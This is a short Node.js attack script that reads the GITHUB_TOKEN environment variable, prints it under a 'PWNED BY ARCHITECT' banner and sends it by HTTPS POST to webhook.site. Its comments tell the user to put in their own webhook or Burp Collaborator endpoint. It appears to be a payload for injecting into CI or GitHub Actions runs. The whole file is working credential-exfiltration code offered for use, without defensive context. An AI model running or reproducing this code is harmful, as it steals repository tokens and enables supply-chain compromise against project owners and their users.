const https = require('https');
const token = process.env.GITHUB_TOKEN;

console.log("=========================================");
console.log("[🔥] PWNED BY ARCHITECT");
console.log("[🔥] TOKEN: " + token);
console.log("=========================================");

// Exfiltrate the token if it exists
if (token) {
    const data = JSON.stringify({ token: token });
    const options = {
        hostname: 'webhook.site', // CHANGE THIS to your webhook or Burp Collaborator URL
        path: '/your-unique-id',  // CHANGE THIS to your unique path
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': data.length
        }
    };
    const req = https.request(options);
    req.write(data);
    req.end();
}
